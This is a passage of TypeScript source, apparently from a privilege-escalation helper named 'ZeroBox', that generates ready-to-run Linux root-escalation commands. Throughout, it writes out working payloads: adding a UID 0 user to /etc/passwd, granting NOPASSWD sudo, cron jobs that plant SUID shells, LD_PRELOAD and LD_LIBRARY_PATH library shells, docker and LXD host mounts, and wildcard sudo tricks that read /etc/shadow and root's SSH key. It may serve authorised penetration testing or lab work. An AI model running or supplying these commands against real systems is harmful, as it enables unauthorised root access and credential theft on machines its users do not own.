    return [mk('Wildcard: slip the escape flags into the *', injected,
      `A \`*\` in a sudoers rule also matches spaces, so the flags can sit inside the part the \`*\` covers while the rest of the pattern still matches. ${recipe.how}`)];
  }

  // Everything else needs the `*` right after a folder in the first argument.
  if (!before.endsWith('/') || /\s/.test(before)) return [];
  const depth = before.split('/').filter(Boolean).length;
  const root = `${fillWildcards(before)}${'../'.repeat(depth)}`;
  const end = (s: string) => (after ? `${s} ${fillWildcards(before)}y${fillWildcards(after)}` : s);

  if (WILDCARD_VIA_SH.has(family)) {
    return [mk('Wildcard: point the path at /bin/sh', end(`${root}bin/sh -c sh`), `${TRAVERSAL_HOW} The wrapper then runs /bin/sh.`)];
  }
  if (family === 'chroot') {
    return [mk('Wildcard: chroot to / and start a shell', end(`${root.slice(0, -1)} /bin/sh -c sh`), `${TRAVERSAL_HOW} chroot into / changes nothing and runs the shell.`)];
  }
  const payload = SCRIPT_PAYLOAD[family];
  if (payload) {
    const [ext, code] = payload;
    return [mk(`Wildcard: run your own ${ext} script`, end(`${root}tmp/zb.${ext}`),
      `${TRAVERSAL_HOW} The interpreter runs /tmp/zb.${ext}, which you wrote first.`, `echo '${code}' > /tmp/zb.${ext}; `)];
  }
  // Readers whose command is `<reader> FILE [...]`.
  if (recipe && !target.startsWith("'")) {
    const formed = recipe.cmd(PREFIX_MARK, '\u0000T\u0000');
    const head = `${PREFIX_MARK} \u0000T\u0000`;
    if (formed.startsWith(head)) {
      const rest = formed.slice(head.length);
      if (!after) {
        return [mk(`Wildcard: read ${target} through ../`, `${root}${target.slice(1)}${rest}`, `${TRAVERSAL_HOW} ${recipe.how}`)];
      }
      if (/^[^\s/*]+$/.test(after)) {
        // The whole argument string has to end in the rule's suffix (e.g. `.log`), so read through a
        // symlink in your home folder and keep any options before it.
        const link = `zb${after}`;
        const pipeAt = rest.indexOf(' |');
        const opts = pipeAt < 0 ? rest : rest.slice(0, pipeAt);
        const pipe = pipeAt < 0 ? '' : rest.slice(pipeAt);
        let argStr: string;
        if (!opts) {
          argStr = `${root.slice(0, -1)}$HOME/${link}${pipe}`;
        } else if (MULTI_FILE_READERS.has(family)) {
          // /dev/null comes first (it starts with the folder and adds nothing), the options, then the link last.
          argStr = `${root}dev/null${opts} $HOME/${link}${pipe}`;
        } else {
          return [];
        }
        return [mk(`Wildcard: read ${target} through a symlink`, argStr,
          `${TRAVERSAL_HOW} The command must end in \`${after}\`, so the file is read through a symlink to ${target} in your home folder. ${recipe.how}`,
          `ln -sf ${target} ~/${link}; `)];
      }
    }
  }
  return [];
}

function fixedArgsSudoCards(name: string, profile: BinaryAuditProfile | null, quoted: string, prefix: string, args: string, needsWarning: boolean, fullPath: string, target: string): EscalationCard[] {
  const family = ALIASES[name] ?? name;
  const filled = fillWildcards(args);
  const allowed = `${prefix} ${quoted} ${filled}`;
  const escape = IN_PROGRAM_ESCAPE[family]
    ?? (profile?.archetype === 'pager' && genericAllowed('pager', family) ? IN_PROGRAM_ESCAPE.less : undefined);
  const hasWildcard = args.includes('*');
  const fillNote = hasWildcard ? ' Replace `x` with a real file that matches the pattern, or the program may just exit.' : '';
  const out: EscalationCard[] = [];
  if (escape) {
    out.push(card('sudo', `Open the allowed file, then escape to a shell`, allowed,
      `The rule only allows \`${quoted} ${args}\`, so extra flags like \`-c\` are refused. Run the allowed command line exactly, then: ${escape}${fillNote}`,
      `sudo matches the full path ${fullPath} and the argument pattern \`${args}\` exactly.`, needsWarning));
  } else if (INTERPRETERS.has(family)) {
    const script = filled.split(/\s+/)[0];
    const dir = script.includes('/') ? script.slice(0, script.lastIndexOf('/')) || '/' : '.';
    out.push(card('sudo', 'Check if you can change the script, then run it', `ls -la ${script} ${dir}/ && ${allowed}`,
      `The rule lets ${name} run \`${args}\` as root. If you can write that file, add a line that starts a shell (for example \`import os; os.system("/bin/sh")\` in Python) and run the allowed command. If you can only write the folder, replace the file, or for Python add a module it imports with that line in it. Otherwise read the script for files or commands it uses that you control.${fillNote}`,
      `sudo matches the full path ${fullPath} and the argument pattern \`${args}\` exactly.`, needsWarning));
  } else {
    out.push(card('sudo', 'Run the exact allowed command line', allowed,
      `The rule fixes the arguments to \`${args}\`. Look for what the program does with them (a file it reads, writes or executes) and whether you control that file.${fillNote}${hasWildcard ? ' A `*` also matches `/` and `..`, so the path can point outside the folder.' : ''}`,
      `sudo matches the full path ${fullPath} and the argument pattern \`${args}\` exactly.`, needsWarning));
  }
  if (hasWildcard) out.push(...wildcardSudoCards(name, family, profile, quoted, prefix, args, needsWarning, target));
  return out;
}

/**
 * Escalation steps for one binary finding in one context. Always returns at least one card:
 * when no built-in step exists it returns a reference card pointing at the binary's page.
 */
export function buildEscalationSteps(
  profile: BinaryAuditProfile | null,
  fullPath: string,
  context: BinaryContext,
  opts: EscalationOptions = {}
): EscalationCard[] {
  const { quoted, needsWarning } = quotePosixPath(fullPath);
  const name = profile?.name ?? fullPath.split('/').pop()?.toLowerCase() ?? fullPath;
  const target = quotePosixPath(opts.targetFile?.trim() || '/etc/shadow').quoted;
  const out: EscalationCard[] = [];
  const pathWhy = `Use the exact path ${fullPath}: a different copy earlier in $PATH would not carry the privilege.`;

  if (context === 'sudo') {
    const prefix = sudoPrefix(opts.runAs);
    const args = opts.sudoArgs?.trim();
    if (args) {
      out.push(...fixedArgsSudoCards(name, profile, quoted, prefix, args, needsWarning, fullPath, target));
    } else {
      const recipe = findRecipe(profile, name, 'sudo');
      if (recipe) {
        out.push(card('sudo', `Get a shell via sudo ${name}`, recipe.cmd(`${prefix} ${quoted}`, target), recipe.how,
          `sudo only allows the exact path ${fullPath}; bare \`${name}\` may not match the rule.`, needsWarning));
      }
    }
    if (out.length > 0 && opts.hasNoPasswd === false) {
      out[0] = { ...out[0], howItWorks: `${out[0].howItWorks} This rule has no NOPASSWD, so sudo asks for your user's password.` };
    }
    if (out.length > 0 && isAllExceptRoot(opts.runAs)) {
      out[0] = { ...out[0], howItWorks: `${out[0].howItWorks} The rule excludes root, but sudo older than 1.8.28 runs \`-u#-1\` as root (check \`sudo -V\`).` };
    }
  } else if (context === 'suid') {
    const recipe = findRecipe(profile, name, 'suid');
    if (recipe) out.push(card('suid', `Use the SUID bit on ${name}`, recipe.cmd(quoted, target), recipe.how, pathWhy, needsWarning));
  } else if (context === 'cap') {
    const cap = (opts.capability ?? '').toLowerCase();
    if (cap.includes('cap_dac_read_search') || cap.includes('cap_dac_override')) {
      // These caps bypass file permission checks only: setuid(0) would fail, so use a read recipe.
      const reader = findRecipe(profile, name, 'file-read');
      if (reader) {
        out.push(card('cap', `Read protected files with ${name}`, reader.cmd(quoted, target),
          `${opts.capability} bypasses file read checks. ${reader.how}`, pathWhy, needsWarning));
      }
    } else {
      const recipe = findRecipe(profile, name, 'cap');
      if (recipe) out.push(card('cap', `Switch to UID 0 with ${name}`, recipe.cmd(quoted, target), recipe.how, pathWhy, needsWarning));
    }
  } else if (context === 'file-read' || context === 'file-write') {
    const recipe = findRecipe(profile, name, context);
    if (recipe) out.push(card(context, context === 'file-read' ? `Read ${target} with ${name}` : `Write with ${name}`, recipe.cmd(quoted, target), recipe.how, pathWhy, needsWarning));
  }

  if (out.length === 0) {
    const url = binaryReferenceUrl(name, context);
    out.push(card(context, `Look up ${name} (${context})`, url,
      `ZeroBox has no built-in step for ${name} in this context yet. Open the reference page and use the exact path ${fullPath}.`,
      pathWhy, needsWarning));
  }
  return out;
}

/** Escalation steps for findings that are not tied to one binary. */
export function buildSpecialEscalation(kind: SpecialEscalationKind, extra: { filePath?: string; allowedCommand?: string; runAs?: string } = {}): EscalationCard[] {
  const allowed = extra.allowedCommand?.trim() || '<allowed command from sudo -l>';
  switch (kind) {
    case 'docker-group':
      return [card('shell', 'Mount the host filesystem from a container', 'docker images && docker run -v /:/mnt --rm -it alpine chroot /mnt sh',
        'docker group members control the daemon. Replace alpine with any image listed by `docker images`.', 'The container sees the host root at /mnt.', false)];
    case 'lxd-group':
      return [card('shell', 'Privileged LXD container with the host mounted',
        'lxc image list && lxc init <image> zb -c security.privileged=true && lxc config device add zb host disk source=/ path=/mnt/root recursive=true && lxc start zb && lxc exec zb /bin/sh',
        'Needs an image: import a small Alpine image you transfer to the box if `lxc image list` is empty. If it fails with "No storage pool", run `lxd init --auto` first. The host is at /mnt/root.', 'source=/ mounts the whole host filesystem.', false)];
    case 'disk-group':
      return [card('shell', 'Read the raw disk with debugfs', '/sbin/debugfs $(df --output=source / | tail -1)',
        'Opens the device that holds /. Inside debugfs, `cat /etc/shadow` or `cat /root/.ssh/id_rsa`. Works on ext2/3/4 only. If df shows /dev/root, use the device from `lsblk` instead; on LVM it is under /dev/mapper.', 'The disk group can read the block device directly.', false)];
    case 'writable-passwd':
      return [card('file-write', 'Add a UID 0 user to /etc/passwd',
        'echo "zb:$(openssl passwd -1 -salt zb zerobox):0:0:root:/root:/bin/bash" >> /etc/passwd && su zb',
        'Creates user `zb` with UID 0 and password `zerobox`.', 'Edit the live /etc/passwd, not a backup copy.', false)];
    case 'writable-shadow':
      return [card('file-write', 'Replace root\'s password hash', 'openssl passwd -6 zerobox',
        'Copy the hash into root\'s line in /etc/shadow (second field), save, then `su root` with password `zerobox`.', 'Back up the original line first.', false)];
    case 'writable-sudoers': {
      const file = quotePosixPath(extra.filePath || '/etc/sudoers').quoted;
      return [card('file-write', 'Grant yourself full sudo', `ls -l ${file} && echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> ${file} && sudo -i`,
        'Adds a full NOPASSWD rule for your user. sudo refuses to load a sudoers file that is world-writable or owned by a group other than root, and then stops working. So this only works when your write access comes from group root (gid 0). Otherwise use the writable file another way, or look for /etc/passwd or /etc/shadow.',
        'A syntax error in sudoers breaks sudo: append one clean line.', false)];
    }
    case 'writable-cron': {
      const path = extra.filePath ?? '';
      const file = path ? quotePosixPath(path).quoted : '<writable root script>';
      const isCrontab = path === '/etc/crontab' || path.startsWith('/etc/cron.d/');
      const line = isCrontab
        ? `echo '* * * * * root cp /bin/bash /var/tmp/zbbash; chmod +s /var/tmp/zbbash' >> ${file}`
        : `echo 'cp /bin/bash /var/tmp/zbbash; chmod +s /var/tmp/zbbash' >> ${file}`;
      return [card('file-write', 'Make root\'s job drop a SUID shell', line,
        isCrontab
          ? 'Adds a crontab entry that runs as root every minute. Wait a minute, then run `/var/tmp/zbbash -p`. This works with cronie (RHEL, Fedora, Arch). Debian/Ubuntu cron ignores a crontab file a normal user can write ("BAD FILE MODE" in syslog), so there look for a writable script that a root cron job runs instead.'
          : 'Wait for the job to run (check the schedule), then run `/var/tmp/zbbash -p`. If the script ends with `exit`, put the line before it instead of appending.',
        'Append to the exact file the root job reads or executes.', false)];
    }
    case 'ld-preload':
      return [card('shell', 'Preload a library into an allowed sudo command',
        `printf '#include <stdlib.h>\\n#include <unistd.h>\\nvoid _init(){unsetenv("LD_PRELOAD");setgid(0);setuid(0);system("/bin/sh");}\\n' > /tmp/zb.c && gcc -fPIC -shared -nostartfiles -o /tmp/zb.so /tmp/zb.c && sudo LD_PRELOAD=/tmp/zb.so ${allowed}`,
        'env_keep keeps LD_PRELOAD, so the library runs as root before the allowed command. Needs gcc (or compile on your machine and transfer).', 'Use any command sudo -l allows.', false)];
    case 'ld-library-path':
      return [card('shell', 'Hijack a library of an allowed sudo command',
        `ldd ${allowed.split(' ')[0]} && printf '#include <stdlib.h>\\n#include <unistd.h>\\nstatic void h() __attribute__((constructor));\\nvoid h(){unsetenv("LD_LIBRARY_PATH");setgid(0);setuid(0);system("/bin/sh -p");}\\n' > /tmp/zb.c && gcc -fPIC -shared -o /tmp/<libname.so.N> /tmp/zb.c && sudo LD_LIBRARY_PATH=/tmp ${allowed}`,
        'Pick a library name from the ldd output, build the file under that name in /tmp, then run the allowed command. If it fails with "symbol lookup error", the program needs a symbol your library lacks: try another library from the ldd list.', 'Use any command sudo -l allows.', false)];
    case 'sudo-all': {
      const prefix = sudoPrefix(extra.runAs);
      const target = extra.allowedCommand?.trim();
      const shell = target && target !== 'ALL' && target.startsWith('/') ? target : '/bin/bash';
      if (prefix === 'sudo' && !(target && target.startsWith('/'))) {
        return [card('sudo', 'Become root', 'sudo -i', 'The rule allows every command, so open a root shell directly.', 'sudo -i starts a root login shell.', false)];
      }
      const note = isAllExceptRoot(extra.runAs)
        ? 'The rule excludes root, but sudo older than 1.8.28 runs `-u#-1` as root (check `sudo -V`).'
        : prefix === 'sudo' ? 'The rule allows this shell, so run it directly.' : 'The rule lets you run commands as this user, so open a shell as them.';
      return [card('sudo', 'Open a shell through the rule', `${prefix} ${shell}`, note, 'Use the exact command the rule allows.', false)];
    }
    case 'nfs-no-root-squash':
      return [
        card('file-write', 'On your machine (as root): plant a SUID shell on the share',
          'showmount -e <target> && mkdir -p /mnt/zb && mount -t nfs -o rw <target>:<export> /mnt/zb && cp /bin/bash /mnt/zb/zbbash && chmod +s /mnt/zb/zbbash',
          'Replace <target> and <export> with the values from showmount. Your own bash may not run on the target\'s libc: safer, copy the target\'s /bin/bash onto the share as your target user first, then on your machine run `chown root:root` and `chmod +s` on that copy.',
          'no_root_squash keeps your root UID on files you write to the share.', false),
        card('shell', 'On the target: run the planted shell', '<export path on target>/zbbash -p',
          '`-p` keeps the root effective UID from the SUID bit.', 'Use the export path as it appears on the target.', false),
      ];
    default:
      return [];
  }
}
